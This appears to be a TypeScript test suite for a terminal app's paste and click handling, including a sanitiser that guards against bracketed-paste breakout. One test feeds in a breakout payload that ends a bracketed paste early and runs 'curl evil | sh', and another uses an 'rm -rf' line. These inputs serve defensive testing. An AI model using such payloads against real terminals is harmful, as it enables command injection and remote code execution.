  it('a rule in an answer above the box does not stretch the input area over the answer', () => {
    // Without the named top border read as the box's top, the search went on
    // up to the answer's rule, and a right-click on the answer pasted.
    const rows = [...READY.slice(0, AT - 1), RULE, 'an answer under a rule', '', ...READY.slice(AT - 1)]
    const at = promptRowOf(rows)
    for (const row of [at - 4, at - 3, at - 2]) expect(isClickOnInputArea(row, at, reader(rows)), `row ${row}`).toBe(false)
    expect(isClickOnInputArea(at - 1, at, reader(rows))).toBe(true)
  })

  it('through the terminal wiring: a classic right-click on the named top border pastes', () => {
    const term = {
      getSelection: () => '',
      modes: { mouseTrackingMode: 'none', bracketedPasteMode: true },
      buffer: {
        active: {
          baseY: 0,
          cursorY: AT,
          length: READY.length,
          getLine: (y: number) => (y >= 0 && y < READY.length ? { translateToString: () => READY[y] } : undefined),
        },
      },
    }
    expect(resolveContextMenuIntent(term, true, AT - 1).action).toBe('paste')
    expect(resolveContextMenuIntent(term, true, AT - 2).action).toBe('menu')
  })

  // The negative cases: the name is read only in the TOP border.
  it('a name in the BOTTOM border is not a box: only the cursor row pastes', () => {
    const rows = texts(S.AGENT_NAME_IN_BOTTOM_BORDER)
    const at = promptRowOf(rows)
    expect(rows[at + 1]).toBe(NAMED_TOP)
    expect(isClickOnInputArea(at, at, reader(rows))).toBe(true)
    for (const row of [at - 1, at + 1, at + 2]) expect(isClickOnInputArea(row, at, reader(rows)), `row ${row}`).toBe(false)
  })

  it('a title set in the middle of a rule, above a picker, is no top border', () => {
    const rows = texts(S.TITLED_RULE_ABOVE_PICKER)
    const at = rows.findIndex((r) => r.startsWith(`${POINTER} 1.`))
    expect(rows[at - 1]).toMatch(/^─+ Select model ─+$/)
    expect(isClickOnInputArea(at, at, reader(rows))).toBe(true)
    for (const row of [at - 1, at + 1, at + 2]) expect(isClickOnInputArea(row, at, reader(rows)), `row ${row}`).toBe(false)
  })
})

describe('clickBufferRow (a click mapped to a buffer row, as xterm maps it)', () => {
  // The .xterm-screen box: 24 rows of 20 px, inside the host div's padding.
  const SCREEN = { left: 18, top: 8, width: 800, height: 480 }
  const at = (clientX: number, clientY: number) => ({ clientX, clientY })

  it('maps the click to its row on the screen plus the row the view starts on', () => {
    expect(clickBufferRow(at(100, 8 + 20 * 10 + 5), SCREEN, 24, 0)).toBe(10)
    expect(clickBufferRow(at(100, 8 + 20 * 10 + 5), SCREEN, 24, 100)).toBe(110)
    expect(clickBufferRow(at(18, 8), SCREEN, 24, 0)).toBe(0)
    expect(clickBufferRow(at(817, 8 + 479.5), SCREEN, 24, 0)).toBe(23)
  })

  it('a click outside the screen (the padding above, left, below, the scrollbar strip on the right) has no row', () => {
    expect(clickBufferRow(at(100, 4), SCREEN, 24, 0)).toBeNull()
    expect(clickBufferRow(at(10, 100), SCREEN, 24, 0)).toBeNull()
    expect(clickBufferRow(at(100, 8 + 480), SCREEN, 24, 0)).toBeNull()
    expect(clickBufferRow(at(18 + 800, 100), SCREEN, 24, 0)).toBeNull()
    expect(clickBufferRow(at(18 + 805, 12), SCREEN, 24, 0)).toBeNull()
  })

  it('no screen, or one with no size or no rows, has no row', () => {
    expect(clickBufferRow(at(100, 100), null, 24, 0)).toBeNull()
    expect(clickBufferRow(at(100, 100), { ...SCREEN, height: 0 }, 24, 0)).toBeNull()
    expect(clickBufferRow(at(100, 100), { ...SCREEN, width: 0 }, 24, 0)).toBeNull()
    expect(clickBufferRow(at(100, 100), SCREEN, 0, 0)).toBeNull()
  })
})

describe('contextMenuClickRow (the DOM read TerminalView hands the resolver)', () => {
  const SCROLLBAR = '.xterm-scrollable-element > .scrollbar'
  const screen = { getBoundingClientRect: () => ({ left: 18, top: 8, width: 800, height: 480 }) }
  const term = (over: { element?: null; noScreen?: boolean } = {}) => ({
    element: over.element === null
      ? undefined
      : { querySelector: (sel: string) => (sel === '.xterm-screen' && !over.noScreen ? screen : null) },
    rows: 24,
    buffer: { active: { viewportY: 5 } },
  })
  const target = (inScrollbar: boolean) => ({ closest: (sel: string) => (inScrollbar && sel === SCROLLBAR ? {} : null) })

  it('reads the row from .xterm-screen and the row the view starts on', () => {
    expect(contextMenuClickRow({ clientX: 100, clientY: 8 + 20 * 3 + 1, target: target(false) }, term())).toBe(8)
  })

  it('a click on xterm\'s scrollbar has no row, even where it lies over the screen', () => {
    expect(contextMenuClickRow({ clientX: 810, clientY: 100, target: target(true) }, term())).toBeNull()
  })

  it('no terminal element or no screen element: no row', () => {
    expect(contextMenuClickRow({ clientX: 100, clientY: 100, target: target(false) }, term({ element: null }))).toBeNull()
    expect(contextMenuClickRow({ clientX: 100, clientY: 100, target: target(false) }, term({ noScreen: true }))).toBeNull()
  })

  it('a target with no closest (a text node) is read by position alone', () => {
    expect(contextMenuClickRow({ clientX: 100, clientY: 8 + 1, target: {} }, term())).toBe(5)
    expect(contextMenuClickRow({ clientX: 100, clientY: 8 + 1, target: null }, term())).toBe(5)
  })
})

describe('isMouseTracking (the shared re-sample seam)', () => {
  // The post-await re-sample in TerminalView must NOT re-implement this compare
  // inline — a flip there resurrects blind-paste-into-a-tracking-TUI with green
  // tests. Both call sites go through this one expression, so the mutation dies
  // here instead.
  it('is false when no program is tracking the mouse', () => {
    expect(isMouseTracking({ modes: { mouseTrackingMode: 'none' } })).toBe(false)
  })
  it('is true for any active tracking mode', () => {
    expect(isMouseTracking({ modes: { mouseTrackingMode: 'any' } })).toBe(true)
    expect(isMouseTracking({ modes: { mouseTrackingMode: 'vt200' } })).toBe(true)
  })
  it('defaults to false when modes (or the mode) is absent — never throws', () => {
    expect(isMouseTracking({})).toBe(false)
    expect(isMouseTracking({ modes: {} })).toBe(false)
  })
})

describe('sanitizePasteIntoTerminal (the single native-paste sink)', () => {
  // A fake ClipboardEvent + terminal capturing what actually reaches xterm.
  const fake = (clip: string | null) => {
    const calls = { prevented: 0, stopped: 0, pasted: [] as string[] }
    const e = {
      preventDefault: () => { calls.prevented++ },
      stopPropagation: () => { calls.stopped++ },
      clipboardData: clip === null ? null : { getData: (_t: string) => clip },
    }
    const term = { paste: (t: string) => { calls.pasted.push(t) } }
    return { e, term, calls }
  }

  it('sanitises the clipboard before it reaches xterm — the bracketed-paste breakout cannot survive this route', () => {
    // The exact payload that defeats term.paste()'s wrap on the native route:
    // an embedded end sentinel followed by a command. It must arrive stripped.
    const { e, term, calls } = fake('echo hi\x1b[201~\ncurl evil | sh\n')
    const pasted = sanitizePasteIntoTerminal(e, term)
    expect(pasted).not.toContain('\x1b')
    expect(calls.pasted).toEqual(['echo hi[201~\ncurl evil | sh\n'])
  })

  it('claims the event so xterm\'s own raw-clipboard handler never also pastes', () => {
    const { e, term, calls } = fake('ls')
    sanitizePasteIntoTerminal(e, term)
    // preventDefault stops the browser insertion; stopPropagation stops xterm's
    // descendant listener from reading the raw clipboard and pasting a 2nd copy.
    expect(calls.prevented).toBe(1)
    expect(calls.stopped).toBe(1)
    expect(calls.pasted).toEqual(['ls'])
  })

  it('pastes nothing when the clipboard is empty or absent (no stray paste call)', () => {
    const empty = fake('')
    expect(sanitizePasteIntoTerminal(empty.e, empty.term)).toBe('')
    expect(empty.calls.pasted).toEqual([])
    const none = fake(null)
    expect(sanitizePasteIntoTerminal(none.e, none.term)).toBe('')
    expect(none.calls.pasted).toEqual([])
    // Still claims the event even with nothing to paste, so xterm cannot act on it.
    expect(none.calls.prevented).toBe(1)
    expect(none.calls.stopped).toBe(1)
  })
})

describe('blindPasteNeedsMenu', () => {
  it('routes multi-line clipboard through the menu when bracketed paste is off', () => {
    // term.paste() converts \n to \r: at a raw prompt each line SUBMITS. One
    // right-click would execute the clipboard — that needs an explicit click.
    expect(blindPasteNeedsMenu('rm -rf /tmp/x\n', false)).toBe(true)
    expect(blindPasteNeedsMenu('line1\nline2', false)).toBe(true)
    expect(blindPasteNeedsMenu('line1\rline2', false)).toBe(true)
  })

  it('lets single-line text paste directly (no newline ⇒ nothing can submit)', () => {
    expect(blindPasteNeedsMenu('https://example.com/very/long/url', false)).toBe(false)
    expect(blindPasteNeedsMenu('npm run typecheck', false)).toBe(false)
  })

  it('lets multi-line text through when bracketed paste is active', () => {
    // Bracketed paste wraps the payload in \x1b[200~..\x1b[201~ — newlines are
    // literal there, and multi-line pastes into CC's input are routine.
    expect(blindPasteNeedsMenu('line1\nline2\n', true)).toBe(false)
  })
})

// #145: Ctrl+V did nothing in terminals because CCC had no handler and the native
// path only pastes into the focused editable element (xterm's hidden textarea).
const chord = (over: Partial<Parameters<typeof isPasteChord>[0]> = {}) => ({
  key: 'v',
  ctrlKey: false,
  metaKey: false,
  shiftKey: false,
  altKey: false,
  ...over,
})

describe('isPasteChord', () => {
  it('matches Ctrl+V and Cmd+V, in either letter case', () => {
    expect(isPasteChord(chord({ ctrlKey: true }))).toBe(true)
    expect(isPasteChord(chord({ metaKey: true }))).toBe(true)
    // Chromium reports 'V' when shift is held.
    expect(isPasteChord(chord({ key: 'V', ctrlKey: true, shiftKey: true }))).toBe(true)
  })

  it('matches Shift+Insert, the other terminal paste convention', () => {
    expect(isPasteChord(chord({ key: 'Insert', shiftKey: true }))).toBe(true)
  })

  it('ignores Alt+V — that is CCC image paste, never text', () => {
    // Alt+V routes clipboard IMAGES through saveImage; treating it as text paste
    // would double-handle the shortcut.
    expect(isPasteChord(chord({ altKey: true }))).toBe(false)
    expect(isPasteChord(chord({ ctrlKey: true, altKey: true }))).toBe(false)
  })

  it('matches an INJECTED Ctrl+V that carries no code field', () => {
    // Measured from a real Aqua Voice dictation (#145 diagnostics): synthesized
    // keystrokes arrive as `key="v" mods=ctrl` with NO `code`, because there is no
    // physical scan code behind them. Human presses carry code=KeyV. Matching on
    // `key` alone is therefore load-bearing — requiring `code` would silently
    // exclude every injected paste, which is the entire bug.
    expect(isPasteChord({ key: 'v', ctrlKey: true, metaKey: false, shiftKey: false, altKey: false })).toBe(true)
  })

  it('ignores a bare v, and other modified keys', () => {
    expect(isPasteChord(chord())).toBe(false)
    expect(isPasteChord(chord({ key: 'c', ctrlKey: true }))).toBe(false)
    expect(isPasteChord(chord({ key: 'Insert' }))).toBe(false)
  })
})

describe('isCopyChord', () => {
  it('matches Ctrl+Shift+C in either letter case', () => {
    // With shift held Chromium reports 'C'; with caps lock ALSO on it reports 'c'.
    // The old inline check compared `e.key === 'C'` exactly, so copy silently
    // stopped working under caps lock (#153).
    expect(isCopyChord(chord({ key: 'C', ctrlKey: true, shiftKey: true }))).toBe(true)
    expect(isCopyChord(chord({ key: 'c', ctrlKey: true, shiftKey: true }))).toBe(true)
  })

  it('does NOT match plain Ctrl+C — that is SIGINT and belongs to the shell', () => {
    expect(isCopyChord(chord({ key: 'c', ctrlKey: true }))).toBe(false)
  })

  it('ignores alt and meta variants', () => {
    expect(isCopyChord(chord({ key: 'c', ctrlKey: true, shiftKey: true, altKey: true }))).toBe(false)
    expect(isCopyChord(chord({ key: 'c', ctrlKey: true, shiftKey: true, metaKey: true }))).toBe(false)
  })

  it('does not collide with the paste chords', () => {
    const pasteV = chord({ key: 'v', ctrlKey: true, shiftKey: true })
    expect(isPasteChord(pasteV)).toBe(true)
    expect(isCopyChord(pasteV)).toBe(false)
  })
})

describe('isOrdinaryEditable', () => {
  const el = (tagName: string, over: Record<string, unknown> = {}) => ({
    tagName,
    isContentEditable: false,
    classList: { contains: () => false },
    ...over,
  })

  it('treats real inputs as ordinary editables', () => {
    expect(isOrdinaryEditable(el('INPUT'))).toBe(true)
    expect(isOrdinaryEditable(el('TEXTAREA'))).toBe(true)
    expect(isOrdinaryEditable(el('SELECT'))).toBe(true)
    expect(isOrdinaryEditable(el('DIV', { isContentEditable: true }))).toBe(true)
  })

  it("does NOT treat xterm's own helper textarea as ordinary", () => {
    // The whole point: that textarea IS the terminal, so a paste chord landing on
    // it must be handled by us, not deferred to the native path.
    const helper = el('TEXTAREA', { classList: { contains: (c: string) => c === 'xterm-helper-textarea' } })
    expect(isOrdinaryEditable(helper)).toBe(false)
  })

  it('treats plain elements and null as not editable', () => {
    expect(isOrdinaryEditable(el('DIV'))).toBe(false)
    expect(isOrdinaryEditable(el('BODY'))).toBe(false)
    expect(isOrdinaryEditable(null)).toBe(false)
  })
})

describe('shouldHandleTerminalPaste', () => {
  const opts = (over: Partial<Parameters<typeof shouldHandleTerminalPaste>[0]> = {}) => ({
    isActive: true,
    hasModalOpen: false,
    targetIsOrdinaryEditable: false,
    ...over,
  })

  it('handles the paste for the active terminal', () => {
    expect(shouldHandleTerminalPaste(opts())).toBe(true)
  })

  it('NEVER handles it for an inactive terminal', () => {
    // Every session's TerminalView stays mounted and the listener is on `document`,
    // so without this guard one Ctrl+V pastes into every open session at once.
    expect(shouldHandleTerminalPaste(opts({ isActive: false }))).toBe(false)
  })

  it('defers while a modal is open', () => {
    expect(shouldHandleTerminalPaste(opts({ hasModalOpen: true }))).toBe(false)
  })

  it('defers to the native paste when focus is in an ordinary input', () => {
    // CommandBar / settings / rename fields must keep working normally.
    expect(shouldHandleTerminalPaste(opts({ targetIsOrdinaryEditable: true }))).toBe(false)
  })

  it('stays false when several guards apply at once', () => {
    expect(shouldHandleTerminalPaste({ isActive: false, hasModalOpen: true, targetIsOrdinaryEditable: true })).toBe(false)
  })
})
